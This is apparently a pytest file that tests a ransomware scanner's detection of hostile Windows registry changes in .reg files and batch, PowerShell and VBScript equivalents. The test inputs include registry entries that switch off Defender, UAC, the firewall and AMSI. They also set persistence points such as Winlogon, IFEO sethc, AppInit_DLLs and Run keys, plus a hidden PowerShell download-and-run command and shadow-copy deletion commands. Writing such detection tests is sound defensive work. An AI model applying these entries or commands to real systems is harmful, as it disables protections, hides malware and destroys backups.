"""CR-136. A registry file changes what a `reg add` changes, so it counts the same.
Inert texts: nothing is imported or started."""

import pytest

import RansomwareScanner as RS
from tests.test_scanner_integration import _config

HEAD = "Windows Registry Editor Version 5.00\r\n\r\n"
SOFTWARE = r"HKEY_LOCAL_MACHINE\SOFTWARE"
WINDOWS, NT = SOFTWARE + r"\Microsoft\Windows\CurrentVersion", SOFTWARE + r"\Microsoft\Windows NT\CurrentVersion"
SERVICES, USER = r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services", "HKEY_CURRENT_USER"
DEFENDER = SOFTWARE + r"\Policies\Microsoft\Windows Defender"
AMSI = SOFTWARE + r"\Microsoft\AMSI\Providers\{2781761E-28E0-4109-99FE-B9D127C57AFE}"
LOCAL = r"C:\Users\Public\update.exe"
FETCH = r"powershell.exe -w hidden -c iwr http://203.0.113.7/a.exe -OutFile $env:TEMP\a.exe; start $env:TEMP\a.exe"

SWITCHED = {
    "Defender": (DEFENDER, "DisableAntiSpyware", 1),
    "watching": (DEFENDER + r"\Real-Time Protection", "DisableRealtimeMonitoring", 1),
    "exclusion": (SOFTWARE + r"\Microsoft\Windows Defender\Exclusions\Paths", "C:\\", 0),
    "service of Defender": (SERVICES + r"\WinDefend", "Start", 4),
    "questions of Windows": (WINDOWS + r"\Policies\System", "EnableLUA", 0),
    "Task Manager": (USER + r"\Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr", 1),
    "firewall": (SERVICES + r"\SharedAccess\Parameters\FirewallPolicy\StandardProfile", "EnableFirewall", 0),
    "System Restore": (SOFTWARE + r"\Policies\Microsoft\Windows NT\SystemRestore", "DisableSR", 1),
    "macro warnings": (USER + r"\Software\Microsoft\Office\16.0\Word\Security", "VBAWarnings", 1),
    "readable passwords": (r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest",
                           "UseLogonCredential", 1),
}
STARTS = {
    "desktop": (NT + r"\Winlogon", "Shell"), "logon": (NT + r"\Winlogon", "Userinit"),
    "instead of a program": (NT + r"\Image File Execution Options\sethc.exe", "Debugger"),
    "logon script": (USER + r"\Environment", "UserInitMprLogonScript"),
    "policy": (WINDOWS + r"\Policies\Explorer\Run", "1"),
    "active setup": (SOFTWARE + r"\Microsoft\Active Setup\Installed Components\{A1}", "StubPath"),
    "command window": (USER + r"\Software\Microsoft\Command Processor", "AutoRun"),
    "old load value": (USER + r"\Software\Microsoft\Windows NT\CurrentVersion\Windows", "Load"),
    "another user": (r"HKEY_USERS\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run", "a"),
}


@pytest.fixture(scope="module")
def scan(tmp_path_factory):
    tmp = tmp_path_factory.mktemp("registry")
    scanner = RS.RansomwareScanner(_config(tmp, isolate_scans=False, qr_scan_enabled=False))

    def run(name, text, encoding="utf-16"):
        path = tmp / "scan" / name
        path.write_bytes(text.encode(encoding))
        result = scanner.scan_file(str(path))
        assert not result["scan_results"].get("layer_errors")
        return result
    return run


def _reg(key, name, data):
    name = "@" if name == "@" else '"' + name.replace("\\", "\\\\") + '"'
    return f"{HEAD}[{key}]\r\n{name}={data}\r\n"


def _text(value):
    return '"' + value.replace("\\", "\\\\").replace('"', '\\"') + '"'


def _bytes(value, kind):
    return f"hex({kind}):" + ",".join(f"{byte:02x}" for byte in (value + "\0").encode("utf-16-le"))


def _batch(key, name, kind, data):
    return f'@echo off\r\nreg add "{key}" /v "{name}" /t {kind} /d "{data}" /f\r\n'


@pytest.mark.parametrize("what", SWITCHED)
def test_protection_that_is_switched_off_counts_as_in_a_batch_file(scan, what):
    key, name, number = SWITCHED[what]
    twin = scan("twin.bat", _batch(key, name.rstrip("\\"), "REG_DWORD", number), "ascii")
    assert twin["risk_score"] >= 40
    for data in (f"dword:{number:08x}", f"hex(4):0{number},00,00,00", f"hex:0{number},00,00,00"):
        assert scan("entry.reg", _reg(key, name, data))["risk_score"] == twin["risk_score"], data
    assert scan("entry.reg", _reg(key.lower(), name.upper(), f"dword:{number}"), "ascii")["risk_score"] >= 40


@pytest.mark.parametrize("what", STARTS)
def test_every_place_that_windows_starts_from_counts(scan, what):
    key, name = STARTS[what]
    assert scan("twin.bat", _batch(key, name, "REG_SZ", LOCAL), "ascii")["risk_score"] >= 25
    for encode in (_text, lambda value: _bytes(value, 1), lambda value: _bytes(value, 2)):
        assert scan("entry.reg", _reg(key, name, encode(LOCAL)))["risk_score"] >= 25
        assert scan("entry.reg", _reg(key, name, encode(FETCH)))["risk_score"] >= 50


@pytest.mark.parametrize("data", [
    _text(FETCH) + " ; a remark", _text(FETCH) + ' ;"', "  " + _text(FETCH) + ";x",
    _bytes(FETCH, 2).replace(",", ",\\\r\n  ", 9), _bytes(FETCH, 2).replace(",", ",\\ ; a remark\r\n ; more\r\n\r\n  ", 9)])
@pytest.mark.parametrize("key,name", [(WINDOWS + r"\Run", "Update"), STARTS["desktop"]])
def test_remarks_hide_nothing(scan, key, name, data):
    assert scan("entry.reg", _reg(key, name, data))["risk_score"] >= 50


@pytest.mark.parametrize("line", ["[ a]", "[\ta]", "[HKEY_CURRENT_USER\\a", "["])
def test_a_line_that_is_no_key_does_not_end_the_key_before(scan, line):
    text = f'{HEAD}[{WINDOWS}\\Run]\r\n{line}\r\n"a"={_text(LOCAL)}\r\n'
    assert scan("entry.reg", text)["risk_score"] >= 25


def test_the_old_format_writes_texts_in_single_bytes(scan):
    data = "hex(2):" + ",".join(f"{byte:02x}" for byte in (LOCAL + "\0").encode())
    result = scan("entry.reg", _reg(WINDOWS + r"\Run", "a", data).replace(HEAD, "REGEDIT4\r\n\r\n"), "ascii")
    assert result["risk_score"] >= 25 and result["scan_status"] == "complete"


@pytest.mark.parametrize("name, form", [
    ("a.bat", 'reg add "HKCU{key}" /v {value} /t REG_SZ /d "{data}" /f'), ("b.bat", 'reg add "HKCU{key}" /d "{data}" /f /v {value}'),
    ("a.ps1", "New-ItemProperty 'HKCU:{key}' {value} -Value '{data}' -Force"),
    ("b.ps1", "Set-ItemProperty -Value '{data}' -Path 'HKCU:{key}' -Name {value}"),
    ("a.vbs", 'CreateObject("WScript.Shell").RegWrite "HKCU{key}\\{value}", "{data}"')])
def test_the_places_count_in_every_form_of_a_script(scan, name, form):
    key = r"\Software\Microsoft\Windows NT\CurrentVersion\Windows"
    for value, data in (("load", LOCAL), ("Run", LOCAL), ("AppInit_DLLs", LOCAL.replace("exe", "dll"))):
        assert scan(name, form.format(key=key, value=value, data=data), "ascii")["risk_score"] >= 25, value
    assert scan(name, form.format(key=key, value="Device", data=r"C:\Tools\run.exe"), "ascii")["risk_score"] == 0


def test_a_library_for_every_program_counts(scan):
    data = r"C:\Users\Public\a.dll"
    assert scan("entry.reg", _reg(NT + r"\Windows", "AppInit_DLLs", _text(data)))["risk_score"] >= 25
    assert scan("twin.bat", _batch(NT + r"\Windows", "AppInit_DLLs", "REG_SZ", data), "ascii")["risk_score"] >= 25


def test_a_way_around_the_questions_of_windows_counts(scan):
    key = USER + r"\Software\Classes\ms-settings\shell\open\command"
    assert scan("entry.reg", _reg(key, "@", _text(LOCAL)))["risk_score"] >= 50


def test_a_removed_key_can_switch_off_the_script_checks(scan):
    assert scan("entry.reg", f"{HEAD}[-{AMSI}]\r\n")["risk_score"] >= 40


@pytest.mark.parametrize("command", [FETCH, "vssadmin.exe delete shadows /all /quiet",
                                     "cmd.exe /c wbadmin delete catalog -quiet"])
def test_a_dangerous_command_counts_in_whatever_key_it_stands(scan, command):
    assert scan("entry.reg", _reg(USER + r"\Software\Classes\.abc\shell\open\command", "@", _text(command)))[
        "risk_score"] >= 50


def test_commands_of_different_values_are_no_pair(scan):
    base = USER + r"\Software\Classes\Example.{}\shell\open\command"
    fetch, start = "cmd.exe /c curl https://example.com/help.txt -o help.txt", "cmd.exe /c start notepad.exe"
    entries = [_reg(base.format(n), "@", _text(command)) for n, command in enumerate((fetch, start))]
    alone = [scan("entry.reg", entry)["risk_score"] for entry in entries]
    assert alone == [0, 0] and scan("entry.reg", entries[0] + entries[1].replace(HEAD, ""))["risk_score"] == 0


@pytest.mark.parametrize("key,name,data", [
    (NT + r"\Winlogon", "Shell", _text("explorer.exe")),
    (NT + r"\Winlogon", "Userinit", _text(r"C:\Windows\system32\userinit.exe,")),
    (NT + r"\Windows", "AppInit_DLLs", _text("")), (NT + r"\Windows", "LoadAppInit_DLLs", "dword:00000000"),
    (DEFENDER, "DisableAntiSpyware", "dword:00000000"), (DEFENDER, "DisableAntiSpyware", "-"),
    (WINDOWS + r"\Policies\System", "EnableLUA", "dword:00000001"),
    (SERVICES + r"\WinDefend", "Start", "dword:00000002"),
    (USER + r"\Software\Microsoft\Command Processor", "AutoRun", _text("")),
    (USER + r"\Software\Microsoft\Command Processor", "AutoRun", "-"),
    (USER + r"\Environment", "Path", _text(r"C:\Tools;C:\Tools\bin")),
    (USER + r"\Software\Example\Winlogon Viewer", "Theme", _text("dark")),
    (r"HKEY_CLASSES_ROOT\Directory\shell\cmdhere\command", "@", _text('cmd.exe /s /k pushd "%V"')),
    (r"HKEY_CLASSES_ROOT\*\shell\runas\command", "@",
     _text('cmd.exe /c takeown /f "%1" && icacls "%1" /grant administrators:F')),
    (r"HKEY_CLASSES_ROOT\dllfile\shell\open\command", "@", _text(r"rundll32.exe shell32.dll,OpenAs_RunDLL %1")),
])
def test_ordinary_values_do_not_count(scan, key, name, data):
    result = scan("entry.reg", _reg(key, name, data))
    assert (result["risk_score"], result["scan_status"]) == (0, "complete")


def test_a_script_that_puts_back_the_value_of_windows_does_not_count(scan):
    command = _batch(NT + r"\Winlogon", "Userinit", "REG_SZ", r"C:\Windows\system32\userinit.exe,")
    assert scan("repair.bat", command, "ascii")["risk_score"] == 0
    worse = command.replace("userinit.exe,", "userinit.exe," + LOCAL)
    assert scan("repair.bat", worse, "ascii")["risk_score"] >= 25


def test_a_change_is_found_among_many_ordinary_ones(scan):
    many = "".join(f'[{USER}\\Software\\Example\\{n}]\r\n"Name"="{n}"\r\n"Size"=dword:{n:08x}\r\n' for n in range(20_000))
    result = scan("export.reg", HEAD + many)
    assert (result["risk_score"], result["scan_status"]) == (0, "complete")
    key, name, number = SWITCHED["Defender"]
    assert scan("export.reg", HEAD + many + f'[{key}]\r\n"{name}"=dword:{number:08x}\r\n')["risk_score"] >= 50


def test_more_changes_than_are_judged_are_called_unread(scan):
    values = "".join(f'"DisableAntiSpyware{n}"=dword:00000000\r\n' for n in range(50_100))
    assert scan("many.reg", f"{HEAD}[{DEFENDER}]\r\n{values}")["scan_status"] == "partial"
